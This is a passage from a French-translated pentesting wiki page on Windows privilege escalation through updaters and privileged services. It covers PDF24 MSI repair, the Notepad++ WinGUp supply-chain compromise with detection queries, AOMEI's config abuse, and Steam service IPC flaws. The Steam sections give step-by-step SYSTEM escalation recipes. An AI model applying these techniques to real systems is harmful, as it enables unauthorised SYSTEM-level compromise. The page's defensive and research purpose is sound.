PDF24 Creator 11.15.1 illustre un autre risque lié à la réparation MSI : son action personnalisée d’installation de l’imprimante peut ouvrir une console visible avec les privilèges SYSTEM pendant la réparation. Le fournisseur a modifié le programme d’installation MSI dans la version 11.15.2 pour remédier à ce comportement. Une ancienne version du produit constitue seulement une piste de triage. Vérifiez le package MSI enregistré ou accessible, si cet utilisateur peut lancer une réparation, si l’action personnalisée vulnérable et le délai lié au fichier journal sont présents, et si un bureau interactif peut afficher la console. Le délai signalé reposait sur un oplock sur `faxPrnInst.log` ; le fait que le fichier soit accessible en écriture ne constitue pas à lui seul la condition d’accès. Un shell non interactif, un package inaccessible ou un programme d’installation corrigé peut interrompre la chaîne. Ce problème ne dépend pas de `AlwaysInstallElevated` et diffère du remplacement d’un script temporaire au nom prévisible.

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>Détournement à distance de la chaîne d’approvisionnement via une validation faible du programme de mise à jour (WinGUp / Notepad++)

Entre juin 2025 et décembre 2025, des attaquants ayant compromis l’infrastructure d’hébergement derrière le processus de mise à jour de Notepad++ ont transmis de manière sélective des manifestes malveillants à des victimes ciblées. Les anciens programmes de mise à jour basés sur WinGUp ne vérifiaient pas complètement l’authenticité des mises à jour ; une réponse XML malveillante pouvait donc rediriger les clients vers des URL contrôlées par les attaquants. Comme le client acceptait le contenu HTTPS sans vérifier à la fois la chaîne de certificats de confiance et la validité de la signature PE du programme d’installation téléchargé, les victimes ont téléchargé et exécuté un `update.exe` NSIS piégé.<sup>[[12]](#references)[[13]](#references)</sup>

Déroulement opérationnel (aucun exploit local requis) :
1. **Interception de l’infrastructure** : compromettre le CDN/l’hébergement et répondre aux vérifications de mise à jour avec des métadonnées d’attaquant pointant vers une URL de téléchargement malveillante.
2. **NSIS piégé** : le programme d’installation récupère/exécute une charge utile et exploite deux chaînes d’exécution :
   - **Utilisation d’un binaire signé fourni par l’attaquant et chargement latéral** : inclure le fichier signé de Bitdefender `BluetoothService.exe` et déposer une DLL malveillante `log.dll` dans son chemin de recherche. Lorsque le binaire signé s’exécute, Windows charge latéralement `log.dll`, qui déchiffre puis charge de manière réfléchie la porte dérobée Chrysalis (protégée par Warbird et utilisant le hachage d’API pour entraver la détection statique).
   - **Injection de shellcode par script** : NSIS exécute un script Lua compilé qui utilise des API Win32 (p. ex., `EnumWindowStationsW`) pour injecter du shellcode et déployer Cobalt Strike Beacon.<sup>[[12]](#references)</sup>

Mesures de renforcement et de détection pour tout programme de mise à jour automatique :
- Imposez la **vérification du certificat et de la signature** du programme d’installation téléchargé (épingler le signataire du fournisseur, rejeter les CN/chaînes non concordants) et signez également le manifeste de mise à jour (p. ex., XMLDSig). Bloquez les redirections contrôlées par le manifeste, sauf si elles sont validées.
- Considérez le **chargement latéral d’un binaire signé fourni par l’attaquant** comme un indicateur de détection après téléchargement : déclenchez une alerte lorsqu’un EXE signé d’un fournisseur charge une DLL dont le nom provient de l’extérieur de son chemin d’installation canonique (p. ex., Bitdefender chargeant `log.dll` depuis Temp/Downloads), ainsi que lorsqu’un programme de mise à jour dépose/exécute des programmes d’installation temporaires portant une signature qui n’est pas celle du fournisseur.
- Surveillez les **artefacts propres au logiciel malveillant** observés dans cette chaîne (utiles comme indicateurs génériques) : le mutex `Global\Jdhfv_1.0.1`, les écritures anormales de `gup.exe` dans `%TEMP%` et les étapes d’injection de shellcode pilotées par Lua.
- Notepad++ a réagi en renforçant WinGUp dans la version 8.8.9 et les suivantes : le XML renvoyé est désormais signé (XMLDSig), et les versions récentes imposent la vérification du certificat et de la signature du programme d’installation téléchargé au lieu de se fier uniquement au transport.<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – chargement latéral d’un EXE signé par Bitdefender <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> lancement d’un programme d’installation autre que Notepad++</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

Ces schémas s’appliquent à tout programme de mise à jour qui accepte des manifestes non signés ou ne vérifie pas les signataires des programmes d’installation : détournement du réseau + programme d’installation malveillant + chargement latéral signé par l’attaquant permettent l’exécution de code à distance sous couvert de mises à jour « fiables ».

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>Configuration des notifications comme second déclencheur de mise à jour

Un programme de mise à jour peut utiliser des configurations distantes distinctes pour **préparer du contenu et déclencher son exécution**. Cela nécessite le contrôle des configurations ou de leurs réponses ; les rapports ne précisent pas comment l’accès à l’origine a été obtenu. Dans le cas d’AOMEI, `down_html.ini` sélectionnait une URL d’archive, une version (`thrid`) et un MD5 (`Val`) ; l’attaquant a augmenté la version et modifié l’URL ainsi que la somme de contrôle correspondante. Il s’agit de la [défaillance de la frontière de confiance des métadonnées](#2-hijacking-the-update-channel-to-run-code-as-system) décrite plus haut. Le chemin d’exécution supplémentaire passait par `Notifycfg.ini` : ce fichier indiquait à `ABNotify.exe` de charger un fichier `upgrade-now.html` extrait via une URL locale `file:///` dans une WebView. La page accédait automatiquement à un exécutable voisin, que la WebView transmettait au shell système. Le processus enfant héritait des privilèges du programme de notification ; cela ne l’élevait pas intrinsèquement au niveau SYSTEM.<sup>[[17]](#references)[[18]](#references)</sup>

Google a également signalé un fichier `Notifycfg.ini` falsifié, contenant plus de 35 000 sections factices répétées qui contournaient le contrôle de version habituel de ce client. Le rapport n’établit pas l’existence d’un contournement général de l’analyseur syntaxique. L’attaquant a restauré les fichiers distants après des fenêtres de cinq à dix minutes ; seuls les clients interrogeant le serveur pendant ces fenêtres ont donc reçu la configuration modifiée. Ce canal de notification transportait également un leurre distinct de [coercition WebDAV/NTLM](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion) qui ne nécessitait pas l’exécution de l’archive.<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>Amorçage par mémoire partagée vers une IPC de service privilégiée

Ne vous limitez pas à l’énumération des canaux nommés. Un courtier SYSTEM peut exposer un **mappage de fichier** nommé aux autorisations permissives pour établir la connexion, puis dupliquer des handles de canal anonyme dans le processus demandeur. Dans la conception de Steam qui a été testée, `Global\SteamClientService_SharedMemFile` et `Global\SteamClientService_SharedMemLock` coordonnent la négociation entre le PID du client et l’événement ; le service renvoie deux handles de canal, et les requêtes suivantes à préfixe de longueur utilisent `RunInterface` (`0x01`). La DACL du mappage autorisait les clients de tout niveau d’intégrité. L’objet interne `CSteamServiceWin32` de `steamclient64.dll` fournissait un client pratique : résoudre la variable globale propre à la version, appeler `Connect` au slot 0 de la vtable, puis utiliser les mappages d’interfaces au lieu de réimplémenter la négociation. Atteindre l’IPC n’est qu’un prérequis ; c’est la décision de confiance du gestionnaire privilégié qui détermine s’il y a élévation de privilèges. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>Un manifeste signé élargit une liste d’autorisation d’exécutables obsolète

`IClientInstallUtils::AddInstallScriptToWhiteList` (slot 21) vérifie les `kvsignatures` d’un VDF signé, mais enregistre le **chemin d’accès complet de l’exécutable**, et non une identité de fichier immuable. Avec une entrée signée `Run Process`, par exemple `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe`, fournissez un `%INSTALLDIR%` accessible en écriture par l’utilisateur. Placez un exécutable de remplacement à ce chemin d’accès complet, puis appelez `RunInstallScript` (slot 22) avec un VDF non signé dont `Process 1` désigne le chemin autorisé. L’entrée subsiste après l’exécution du script signé jusqu’au redémarrage du service ; dans l’implémentation signalée, aucun contrôle du fichier n’est effectué avant le lancement en tant que SYSTEM. Faites correspondre le nom de fichier déposé à l’entrée signée réelle, et pas seulement à la catégorie de prérequis. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>Le processus enfant du gestionnaire de modules contourne la vérification de signature du chargement direct

`IClientModuleManager::LoadModule` (emplacement 0) accepte les octets d’un module lorsque l’identifiant fourni correspond à leur CRC32. `CallFunctionAsync` (emplacement 3) avec `flags & 8` sélectionne une branche en **processus enfant** , plutôt que la branche de chargement réflexif direct qui vérifie une signature Valve. Le service écrit `legacycompat\servicecall_<CRC>.dll` et lance `legacycompat\steamservice.exe /runfunc ...` depuis le répertoire d’installation. Si ce répertoire est accessible en écriture pour l’utilisateur, placez un exécutable au chemin indiqué en second, chargez n’importe quel module temporaire dont le CRC correspond, puis appelez la méthode asynchrone avec le bit 3 activé. Dans la version signalée, ni l’exécutable enfant ni la DLL écrite sur le disque n’étaient authentifiés. Le module n’a pas besoin de constituer lui-même une charge utile fonctionnelle : c’est l’exécutable enfant substitué qui s’exécute en tant que SYSTEM. <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>Vérification des membres du catalogue avant l’installation d’un pilote avec privilèges élevés

Pour un service mandataire d’installation de pilotes, vérifiez si la validation du catalogue est liée à **l’INF exact transmis au programme d’installation**. Dans le chemin `InstallVrLinkDongleDriver` signalé, `WinVerifyTrust` valide un catalogue et `CryptCATAdminCalcHashFromFileHandle` recherche *au moins un* fichier correspondant dans un répertoire fourni par l’appelant, mais le service exécute ensuite `pnputil /add-driver ... /install` sur `netrtwlanuval.inf` sans établir que cet INF est le membre attendu du catalogue. Un répertoire plat ou propre à une architecture est accepté. Un catalogue signé contenant n’importe quel membre correspondant du répertoire peut donc satisfaire à la vérification faible du service, même si l’INF transmis au programme d’installation privilégié est différent. Ne supposez pas que cela suffit à lui seul à contourner la politique de signature des pilotes de Windows : la réussite de l’installation dépend toujours du package de remplacement et de la politique de l’hôte. <sup>[[19]](#references)[[20]](#references)</sup>

Le service libère ses handles de validation avant que `pnputil` n’ouvre l’INF, créant ainsi une [fenêtre TOCTOU](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk) avec une opération d’installation de pilote comme destination, plutôt qu’une mise à jour d’exécutable. Un oplock peut permettre de synchroniser une substitution entre la vérification et l’ouverture par le programme d’installation. La même IPC expose également le [transfert d’entrées vers le bureau sécurisé](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring), sous réserve de prérequis de consentement distincts. <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références
- [1] [Avis – Netskope Client pour Windows – Élévation locale de privilèges via un serveur malveillant (CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Avis de sécurité Netskope NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – Module Netskope](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – Client IPC/exploit Netskope](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – Exploitation de ASUS DriverHub, MSI Center, Acer Control Centre et Razer Synapse 4](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB : NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – Élévation de privilèges locaux via des fichiers accessibles en écriture dans l’agent Checkmk](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk n° 16361 – Élévation de privilèges dans l’agent Windows](https://checkmk.com/werk/16361)
- [10] [PoC de sensepost/bloatware-pwn](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – Des acteurs étatiques exploitent la chaîne d’approvisionnement de Notepad++](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – mise à jour sur l’incident d’infrastructure détournée](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – Contournement du correctif de CVE-2025-0309 dans le client Netskope pour Windows](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – Découverte de failles d’élévation de privilèges dans Lenovo Vantage](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – MyReport Updater : de gRPC à SYSTEM](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine Threat Analysis Lab – Compromission de la chaîne d’approvisionnement d’AOMEI Backupper](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google Threat Intelligence Group et Mandiant – Enquête sur la falsification éphémère de chaînes d’approvisionnement](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – Tourner la vanne](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – PoC de Turning the Valve](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
